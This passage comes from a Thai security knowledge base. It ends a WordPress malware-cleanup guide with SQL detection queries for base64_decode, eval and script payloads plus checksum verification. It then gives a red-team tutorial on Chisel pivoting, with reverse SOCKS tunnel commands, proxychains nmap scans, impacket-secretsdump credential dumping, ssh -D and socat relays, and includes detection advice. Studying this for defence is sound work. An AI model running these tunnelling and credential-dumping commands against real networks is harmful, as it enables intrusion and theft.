ตาราง `wp_options` (โดยเฉพาะแถวที่ `autoload = 'yes'`) จะถูกโหลดขึ้นมาทำงานทุกครั้งที่มีการเปิดหน้าเว็บ จึงเป็นแหล่งซ่อน Payload ยอดนิยมโดยไม่ต้องแก้ไฟล์ Core:

```sql
-- 1. ตรวจสอบรายชื่อปลั๊กอินที่ถูกเปิดใช้งานจริงใน Serialized Array (มองหาไฟล์ .php แปลกปลอมที่ไม่เคยติดตั้ง)
SELECT option_value FROM wp_options WHERE option_name = 'active_plugins';

-- 2. สแกนหาฟังก์ชันอันตรายหรือสคริปต์ Redirect ที่แฝงอยู่ใน option_value (ตัดแสดง 100 ตัวอักษรแรกป้องกันเทอร์มินัลค้าง)
SELECT option_name, SUBSTRING(option_value, 1, 100) AS snippet
FROM wp_options
WHERE option_value LIKE '%base64_decode%'
   OR option_value LIKE '%eval(%'
   OR option_value LIKE '%<script%';

-- 3. ตรวจสอบว่าค่า URL หลักของเว็บไซต์ถูกแก้เพื่อ Redirect ผู้ใช้ไปเว็บพนัน/มัลแวร์หรือไม่
SELECT option_name, option_value
FROM wp_options
WHERE option_name IN ('siteurl', 'home');

-- 4. การคลีน กรณีที่ 1: ลบแถว Option เถื่อนที่แฮกเกอร์สร้างขึ้นมาเอง (เช่น wp_vcd, class_generic_support)
DELETE FROM wp_options WHERE option_name = 'ชื่อ_option_เถื่อน';

-- 5. การคลีน กรณีที่ 2: อัปเดตคืนค่าที่ถูกต้องให้ Option มาตรฐานของระบบที่ถูกแก้ไข (ห้ามสั่ง DELETE Option หลักของระบบ!)
UPDATE wp_options SET option_value = 'https://yourdomain.com' WHERE option_name = 'siteurl';
UPDATE wp_options SET option_value = 'https://yourdomain.com' WHERE option_name = 'home';

-- พิมพ์ exit เพื่อออกจาก MySQL/MariaDB Shell
EXIT;
```
หลังจากคลีนฐานข้อมูลเสร็จ ต้องสั่งล้างแคชทันทีเพื่อให้ระบบดึงค่าสะอาดจากฐานข้อมูลใหม่:
```bash
wp cache flush
```

### 5.3 การตรวจสอบความสมบูรณ์ของไฟล์ระบบระดับบิต (`Bit-Level Checksum Verification`) และเขียนทับด้วยไฟล์สะอาด
```bash
# 1. เทียบค่า Hash ของไฟล์ WordPress Core ทุกไฟล์บนเซิร์ฟเวอร์กับต้นฉบับทางการจาก WordPress.org
wp core verify-checksums

# 2. หากพบไฟล์ Core ถูกดัดแปลง ให้บังคับดาวน์โหลดไฟล์ Core สะอาดมาเขียนทับทันทีโดยไม่กระทบโฟลเดอร์ wp-content
wp core download --skip-content --force
# (หากพบไฟล์แปลกปลอมนอกเหนือจาก Core ที่ verify-checksums แจ้ง Warning ให้ตามลบไฟล์แปลกปลอมนั้นทิ้งด้วย rm -f)

# 3. ยืนยันความสะอาดซ้ำอีกครั้ง (ต้องได้ข้อความ "Success: WordPress installation verifies against checksums.")
wp core verify-checksums
```

---
[บริบทเอกสาร | หมวด: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec) | ไฟล์: 03 - เจาะระบบเว็บ & Ethical Hacking (WebSec)/03 - Pentest & Red Team/Chisel - Network Pivoting & Tunneling.md | Tags: chisel, lateral-movement, pivoting, proxychains, red-team, tunneling | โยงถึง: master kill chain map - 13 เสาหลักของ kali linux (65 เครื่องมือ)]

# 🚇 เครื่องมือที่ 11: Chisel (Fast TCP/UDP Tunneling & Network Pivoting)

> เชื่อมโยงกลับสู่แผนที่หลัก: Master Kill Chain Map - 13 เสาหลักของ Kali Linux (65 เครื่องมือ)

ทักษะชี้เป็นชี้ตายในสนามจริงเมื่อยึดเครื่องหน้าด่าน (DMZ / Web Server) ได้แล้ว แต่เครื่องเป้าหมายสำคัญอยู่ลึกเข้าไปในวงเครือข่ายภายใน (Internal Subnet) ที่เข้าถึงจากภายนอกโดยตรงไม่ได้

---

## ส่วนที่ 1: เจาะลึกเครื่องมือหลัก — Chisel (80%)

### 1. บทบาทหลักและปัญหาที่แก้ไข
**Chisel** คือเครื่องมือสร้างอุโมงค์เชื่อมต่อเครือข่าย (TCP/UDP Tunneling) ผ่านโปรโตคอล HTTP โดยห่อหุ้มด้วย SSH ใช้ตอบคำถามสำคัญในจังหวะ Lateral Movement / Pivoting ว่า:
> *"เมื่อยึดเครื่องที่อยู่ตรงกลาง (Dual-homed Host) ซึ่งมีขาหนึ่งต่ออินเทอร์เน็ตและอีกขาต่อวง LAN ภายใน (`172.16.x.x`) เราจะส่งทราฟฟิกของเครื่องมือบน Kali (เช่น Nmap, Burp Suite, Impacket, Evil-WinRM) ทะลุผ่านเครื่องตัวกลางนี้เข้าไปยังเป้าหมายข้างในได้อย่างไรโดยไม่ต้องลงเครื่องมือทั้งหมดบนเครื่องตัวกลาง?"*

### 2. กลไกการทำงานเบื้องหลัง (Under the Hood)
- **HTTP Transport + WebSocket + SSH Encryption:** เขียนด้วยภาษา Go (คอมไพล์เป็นไฟล์ Binary เดี่ยวๆ ไม่ต้องพึ่ง Dependency) สื่อสารกันระหว่าง Client และ Server ผ่าน HTTP/WebSocket ทำให้วิ่งผ่าน Firewall หรือ HTTP Proxy ได้เนียนกว่า SSH พอร์ต 22 ปกติ พร้อมเข้ารหัสข้อมูลทั้งหมดด้วย SSH Layer ด้านใน
- **Reverse SOCKS5 Proxy (หัวใจหลักของการทำ Pivoting):**
  - เครื่องเป้าหมายภายในมักติด Firewall ขาเข้า (เชื่อมต่อจาก Kali เข้าไปหาพอร์ตใหม่ตรงๆ ไม่ได้)
  - Chisel แก้ปัญหานี้โดยให้เครื่องตัวกลาง (Client) เป็นฝ่าย **เชื่อมต่อย้อนกลับมา (Reverse)** หาเครื่อง Kali (Server) แล้วเปิดพอร์ต SOCKS5 Proxy ทิ้งไว้บนเครื่อง Kali (เช่น `127.0.0.1:1080`)
  - เมื่อแอปพลิเคชันบน Kali ส่งทราฟฟิกผ่านพอร์ต `1080` แพ็กเก็ตจะถูกส่งย้อนกลับไปตามท่อ HTTP/SSH เข้าไปโผล่ที่การ์ดแลนขาในของเครื่องตัวกลางเสมือนว่า Kali ไปนั่งอยู่ในวง LAN ภายในนั้นด้วยตัวเอง

### 3. ชุดคำสั่งหลักและการใช้งานจริง
สมมติเครื่อง Kali มี IP `10.10.14.2` และเครื่องตัวกลาง (Pivot Host) มี IP ขาใน `172.16.50.10` ซึ่งมองเห็นเป้าหมาย `172.16.50.25`:

1. **ฝั่งเครื่อง Kali (ตั้งตัวเป็น Server รอรับการเชื่อมต่อย้อนกลับ):**
   ```bash
   ./chisel server -p 8000 --reverse
   ```
   - `-p 8000`: เปิดพอร์ต HTTP 8000 รอรับการเชื่อมต่อ
   - `--reverse`: อนุญาตให้ฝั่ง Client ร้องขอเปิด Reverse Port Forwarding หรือ Reverse SOCKS5 ได้
2. **ฝั่งเครื่องตัวกลาง (อัปโหลดไฟล์ Chisel ไปรันเป็น Client):**
   ```bash
   ./chisel client 10.10.14.2:8000 R:socks
   ```
   - `R:socks`: สั่งให้เปิด Reverse SOCKS5 Proxy บนพอร์ตมาตรฐาน `1080` ของเครื่อง Kali (หรือระบุพอร์ตเอง เช่น `R:9050:socks`)
3. **ส่งทราฟฟิกของเครื่องมือบน Kali ทะลุเข้าวงในผ่าน ProxyChains:**
   ตั้งค่าบรรทัดสุดท้ายใน `/etc/proxychains4.conf` ให้ชี้ไปที่ `socks5 127.0.0.1 1080` แล้วรันคำสั่งผ่าน `proxychains`:
   ```bash
   proxychains -q nmap -sT -Pn -p 80,445,3389 172.16.50.25
   proxychains -q impacket-secretsdump corp.local/admin@172.16.50.25
   ```

### 4. ข้อควรระวังและจุดที่มักเข้าใจผิด
- **สแกน Nmap ผ่าน SOCKS Proxy ด้วย `-sS` (SYN Scan) หรือ Ping:** โปรโตคอล SOCKS5 ทำงานระดับ Transport Layer (TCP/UDP Stream) ไม่รองรับ Raw Packet หรือ ICMP Ping ดังนั้นเวลาสแกนผ่าน ProxyChains **ต้องบังคับใช้ `-sT` (TCP Connect Scan) และ `-Pn` (ข้ามการ Ping) เสมอ**
- **เวอร์ชันของ Chisel ฝั่ง Server กับ Client ไม่ตรงกัน:** หากใช้คนละเวอร์ชัน (เช่น v1.9 กับ v1.7) การเชื่อมต่อจะถูกตัดทันที ต้องใช้คู่ไฟล์ที่คอมไพล์มาจากเวอร์ชันเดียวกันเสมอ
- **ลืมตรวจค่า `proxy_dns` ใน ProxyChains:** หากไม่ได้ตั้งค่า DNS ภายในวงเป้าหมายให้เหมาะสม การเปิดหรือปิด `proxy_dns` ผิดจังหวะอาจทำให้การแปลงชื่อเครื่องช้าหรือล้มเหลว

### 5. มุมมองฝั่งป้องกันและการตรวจจับ (Detection & Mitigation)
- **ร่องรอยที่เกิดขึ้น:** เครือข่ายจะเห็น **Long-lived HTTP/WebSocket Connection** ค้างยาวผิดปกติออกไปยัง IP ภายนอกพอร์ตแปลกๆ (เช่น 8000, 8080, 9001) พร้อมเห็นทราฟฟิกสแกนพอร์ตหรือเชื่อมต่อ SMB/RDP พุ่งออกจาก Web Server ใน DMZ เข้าสู่ Internal Subnet ซึ่งผิดไปจากพฤติกรรมปกติของเซิร์ฟเวอร์ตัวนั้น
- **แนวทางรับมือ:** แบ่งแยกเครือข่ายอย่างเคร่งครัด (**Network Segmentation / Zero Trust**) ห้ามเครื่องใน DMZ เชื่อมต่อเข้าโซนภายในโดยไม่ผ่าน Firewall ตรวจสอบ, จำกัดการเชื่อมต่อขาออก (**Strict Egress Filtering**), และตรวจจับไบนารีแปลกปลอมด้วย EDR

---

## ส่วนที่ 2: เครือข่ายความสัมพันธ์ การทดแทน และการต่อยอด (20% × 4)

1. **Ligolo-ng — ตัวทดแทนยุคใหม่ที่เร็วกว่าและไม่ต้องใช้ ProxyChains**
   - สร้าง Virtual Network Interface (`tun`) บนเครื่อง Kali ทำให้ตั้ง `ip route add 172.16.50.0/24 dev ligolo` แล้วสั่ง `nmap -sS`, `ping` หรือเปิดเบราว์เซอร์เข้า IP วงในได้ตรงๆ เหมือนต่อ VPN เข้าไปในวงนั้นเลย
2. **SSH Dynamic Port Forwarding (`ssh -D`) — ตัวทดแทนแบบ Native เมื่อมีบัญชี SSH อยู่แล้ว**
   - หากเครื่องตัวกลางเป็น Linux และมีสิทธิ์ SSH อยู่แล้ว ไม่จำเป็นต้องอัปโหลดไฟล์ Chisel ให้เสี่ยงถูก AV จับ แค่พิมพ์ `ssh -D 1080 user@pivot_host` ก็จะได้ SOCKS5 Proxy บนพอร์ต 1080 ทันที
3. **ProxyChains (`proxychains4`) — ตัวกลางบังคับเส้นทางทราฟฟิกให้วิ่งเข้าอุโมงค์ของ Chisel**
   - ทำหน้าที่ Hook การเรียกฟังก์ชันเชื่อมต่อเครือข่าย (Library Preloading) ของโปรแกรมอย่าง `nmap` หรือ `impacket` แล้วบังคับให้วิ่งผ่านพอร์ต SOCKS5 ของ Chisel ทั้งหมด
4. **`socat` — ตัวต่อยอดสำหรับส่งต่อพอร์ตแบบจุดต่อจุด (Port Forwarding) ซ้อนหลายชั้น**
   - เมื่อมีเครื่องเป้าหมายลึกซ้อนเข้าไปเป็นทอดที่ 2 (`Double Pivot`) ที่ออกอินเทอร์เน็ตไม่ได้ ใช้ `socat` รันบนเครื่องตัวกลางเพื่อทำตัวเป็น Relay รับส่งต่อ Reverse Shell หรือท่อข้อมูลข้ามวงซ้อนชั้น
